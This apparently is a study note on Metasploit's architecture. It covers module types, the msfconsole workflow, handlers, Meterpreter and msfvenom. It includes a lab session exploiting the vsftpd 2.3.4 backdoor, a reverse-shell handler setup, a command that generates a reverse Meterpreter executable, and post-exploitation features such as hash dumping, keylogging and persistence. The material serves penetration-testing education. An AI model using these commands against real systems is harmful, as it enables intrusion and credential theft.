# Metasploit Architecture

## Overview

- **Metasploit Framework (MSF)** is an open-source, Ruby-based exploitation framework.
- It is **modular**: each piece of functionality is a separate module that plugs into the framework core.
- Primary interface: **`msfconsole`** (interactive console).
- Supported by a **database (`msfdb`)** that stores hosts, services, vulnerabilities, credentials, loot, and sessions.
- Used only for **authorized** penetration testing, lab practice, and detection validation.

---

## 1. Framework Architecture (Big Picture)

```text
+---------------------------------------------------------+
|                      msfconsole (UI)                    |
|          (also: msfvenom, msfdb, armitage, RPC)         |
+---------------------------+-----------------------------+
                            |
+---------------------------v-----------------------------+
|                   Framework Core                        |
|  - Module loader / cache                                |
|  - Session manager                                      |
|  - Payload handler (multi/handler)                      |
|  - Job scheduler                                        |
|  - Event / logging system                               |
+-------+-----------+-----------+-----------+-------------+
        |           |           |           |
   +----v---+  +----v----+  +---v-----+  +--v-----+
   |Exploit |  |Auxiliary|  |Payload  |  |  Post  |
   |Modules |  |Modules  |  |Modules  |  |Modules |
   +--------+  +---------+  +---------+  +--------+
        |           |           |           |
   +----v-----------v-----------v-----------v-----+
   |            PostgreSQL Database (msfdb)       |
   |   hosts | services | vulns | creds | loot    |
   |   sessions | workspaces | notes              |
   +----------------------------------------------+
```

---

## 2. Module Types

| Module Type | Purpose | Runs On | Example |
|-------------|---------|---------|---------|
| **Exploit** | Leverages a specific vulnerability to deliver a payload. | Attacker | `exploit/unix/ftp/vsftpd_234_backdoor` |
| **Auxiliary** | Scanning, enumeration, fuzzing, brute-force, sniffing — no payload delivered. | Attacker | `auxiliary/scanner/ssh/ssh_login`, `auxiliary/scanner/portscan/tcp` |
| **Payload** | Code executed **on the target** after successful exploitation. | Target | `payload/linux/x64/shell_reverse_tcp`, `payload/windows/x64/meterpreter/reverse_tcp` |
| **Post** | Actions performed **after a session is established**: enumeration, privesc checks, persistence, pivoting, credential harvesting. | Target (via session) | `post/multi/recon/local_exploit_suggester`, `post/windows/gather/hashdump` |
| **Encoder** | Obfuscates payloads to avoid bad characters and basic AV signatures (limited modern effectiveness). | Attacker | `x86/shikata_ga_nai` |
| **NOP** | Generates No-Operation sleds for payload alignment. | Attacker | `x86/nop` |
| **Evasion** | Attempts to evade AV/EDR (Windows-specific, limited). | Attacker | `windows/windows_defender_exe` |

---

## 3. Module Types in Detail

### 3.1 Exploit Modules

- Contain the **vulnerability trigger** (e.g., buffer overflow, backdoor command, misconfig abuse).
- Require a **compatible payload** to be selected.
- Support `check` (if implemented) to verify target vulnerability without exploitation.
- Organized by platform and service: `exploit/<platform>/<service>/<name>`.

### 3.2 Auxiliary Modules

- **Do not deliver payloads** — they interact with the target service directly.
- Categories:
  - **Scanners** (port, service, version, vuln).
  - **Login brute-forcers** (`ssh_login`, `smb_login`, `ftp_login`).
  - **Enumeration** (SMB shares, SNMP, HTTP directories).
  - **Fuzzers** and **DoS** (intrusive — use with caution).
  - **Sniffers** and **spoofers**.
- Common use: recon before exploitation, credential testing, service validation.

### 3.3 Payload Modules

- Delivered by an exploit after successful code execution.
- **Staged vs Stageless:**
  - **Staged** (`/` in name, e.g., `windows/meterpreter/reverse_tcp`): small stager downloads the full payload.
  - **Stageless** (`_` in name, e.g., `windows/meterpreter_reverse_tcp`): full payload sent at once.
- **Common payload families:**
  - **Shell** — basic command shell.
  - **Meterpreter** — advanced in-memory agent.
  - **VNC / DNS / HTTPS** — specialized transports.
- **Reverse vs Bind:**
  - **Reverse** — target connects back to attacker (best through NAT/firewalls).
  - **Bind** — target listens; attacker connects in (often blocked by firewalls).

### 3.4 Post Modules

- Run **inside an established session**.
- Use cases:
  - **Enumeration:** users, groups, shares, installed software, network config.
  - **Privilege escalation checks:** `local_exploit_suggester`.
  - **Credential access:** `hashdump`, `credential_collector`.
  - **Persistence** (lab only, with authorization).
  - **Pivoting:** route traffic through the session.
  - **Cleanup** and evidence gathering.
- Located at `post/<platform>/<category>/<name>`.

---

## 4. The `msfconsole` Workflow

### 4.1 Step-by-step

| Step | Command | Purpose |
|------|---------|---------|
| 1 | `msfconsole` | Launch the console |
| 2 | `db_status` | Confirm database connection |
| 3 | `workspace -a <name>` | Create a workspace for this engagement |
| 4 | `db_nmap -sV -p- <target>` | Scan and import results directly into DB |
| 5 | `search <keyword>` | Find relevant modules (e.g., `search vsftpd`) |
| 6 | `use <module_path>` | Select the module |
| 7 | `info` | Read module description, references, options |
| 8 | `show options` | List required/optional parameters |
| 9 | `set RHOSTS <ip>` | Set target(s) |
| 10 | `set RPORT <port>` | Set target port (if needed) |
| 11 | `set LHOST <ip>` | Set attacker listener IP |
| 12 | `set LPORT <port>` | Set attacker listener port |
| 13 | `set PAYLOAD <payload>` | Choose compatible payload |
| 14 | `check` | (If supported) Verify vulnerability without exploiting |
| 15 | `exploit` / `run` | Launch the exploit |
| 16 | `sessions -l` | List active sessions |
| 17 | `sessions -i <id>` | Interact with a session |
| 18 | `background` | Background a session (Ctrl+Z) |
| 19 | `run <post_module>` | Run a post module against the session |
| 20 | `loot`, `creds`, `hosts`, `services` | Review collected data |
| 21 | `sessions -k` | Kill session (cleanup) |

### 4.2 Workflow Diagram

```text
Launch msfconsole
       |
       v
Connect DB (db_status) ---> Import scans (db_nmap / db_import)
       |
       v
Search module (search) ---> Select (use)
       |
       v
Inspect (info / show options)
       |
       v
Configure (set RHOSTS / LHOST / PAYLOAD ...)
       |
       v
Verify (check) ---> Exploit (exploit / run)
       |
       v
Session opened (sessions -l / -i)
       |
       v
Post-exploitation (run post/...) ---> Collect loot/creds
       |
       v
Cleanup + Document evidence
```

### 4.3 Example Session (Authorized Lab Only)

```text
msf6 > db_status
[*] Connected to msf. Connection type: postgresql.
msf6 > db_nmap -sV -p 21 192.168.56.101
msf6 > search vsftpd
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 exploit(...) > show options
msf6 exploit(...) > set RHOSTS 192.168.56.101
msf6 exploit(...) > set PAYLOAD cmd/unix/interact
msf6 exploit(...) > run
[*] Command shell session 1 opened
msf6 > sessions -i 1
```

---

## 5. Handlers, Jobs, and Sessions

- **Handler (`multi/handler`):** a listener that waits for incoming payload connections (used for reverse shells, especially with `msfvenom`-generated payloads).

```text
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST <ip>
set LPORT 4444
run -j
```

- **Jobs (`jobs -l`):** backgrounded modules (e.g., handlers, scanners) running independently.
- **Sessions:** active connections to compromised hosts. Managed with `sessions` commands.
- **Workspaces:** separate projects in the DB so engagements don't mix data.

---

## 6. What is Meterpreter?

**Meterpreter** is an advanced, **dynamically loaded, in-memory payload** that provides an interactive command interface with a rich API — without writing files to disk (fileless post-exploitation).

### 6.1 Key Characteristics

| Feature | Description |
|---------|-------------|
| **In-memory execution** | Runs in memory (reflective DLL injection on Windows), reducing on-disk artifacts. |
| **Extensible** | Loads extensions on demand (e.g., `stdapi`, `priv`, `incognito`, `kiwi`). |
| **Encrypted comms** | Default transport is encrypted (TLS), configurable. |
| **Session types** | `meterpreter`, `shell`, `powershell`, etc. |

### 6.2 Core Capabilities (Conceptual)

- **System info:** `sysinfo`, `getuid`, `getpid`.
- **Process control:** `ps`, `migrate`, `kill`.
- **File system:** `ls`, `cd`, `upload`, `download`, `cat`.
- **Credential access:** `hashdump`, `kiwi` (Mimikatz extension — lab only).
- **Privilege escalation:** `getsystem`.
- **Pivoting:** `portfwd`, `route`.
- **Surveillance:** `screenshot`, `keyscan_start`, `webcam_list` (lab only).
- **Persistence:** `persistence` (authorized lab only).

### 6.3 Meterpreter vs Plain Shell

| Aspect | Plain Shell | Meterpreter |
|--------|-------------|-------------|
| Features | Basic command execution | Rich API, dozens of commands |
| Stealth | Leaves command artifacts | In-memory, fewer disk artifacts |
| Pivoting | Manual | Built-in `portfwd` / `route` |
| Extensibility | None | Loadable extensions |
| Detection | Process/command based | Memory/behavior based |

> **Ethical note:** Meterpreter is a powerful post-exploitation tool. It must only be used within **written authorization** on systems you own or are contracted to test.

---

## 7. `msfvenom` (Payload Generation — Overview)

- Standalone tool that combines `msfpayload` + `msfencode`.
- Generates **standalone payloads** (exe, elf, raw, php, war, etc.) for use with a handler.
- Example (lab only):

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f exe -o payload.exe
```

- Then catch it with `exploit/multi/handler`.
- Encoders (`-e`) provide limited obfuscation; modern AV/EDR requires more advanced evasion — outside the scope of a basic methodology.

---

## 8. Architecture Summary

> **Metasploit = Modular Framework Core + (Exploit / Auxiliary / Payload / Post / Encoder / NOP / Evasion) Modules + Session Manager + PostgreSQL Database, driven through `msfconsole`, with Meterpreter as its flagship in-memory post-exploitation payload.**

---

## 9. Quick Reference Table

| Component | Role | Interface |
|-----------|------|-----------|
| `msfconsole` | Main UI | Interactive console |
| `msfvenom` | Payload generator | CLI |
| `msfdb` | Database manager | CLI |
| Exploit modules | Trigger vulnerabilities | `use exploit/...` |
| Auxiliary modules | Scan/enumerate/brute | `use auxiliary/...` |
| Payload modules | Execute on target | `set PAYLOAD ...` |
| Post modules | Post-exploitation | `run post/...` |
| Handlers | Catch reverse connections | `use exploit/multi/handler` |
| Meterpreter | Advanced session payload | `sessions -i <id>` |
| Workspaces | Project isolation in DB | `workspace -a <name>` |

---

## 10. Key Takeaways

- Metasploit is **modular** — learn the module types to know what each does.
- `msfconsole` workflow is **repeatable**: search -> use -> set -> check -> exploit -> post -> report.
- **Auxiliary** modules are for recon/scanning; **exploit** modules are for gaining access; **post** modules are for what happens next.
- **Meterpreter** is the advanced, in-memory payload that turns a foothold into deep post-exploitation capability.
- Always document commands and evidence for the final report, and clean up sessions after the engagement.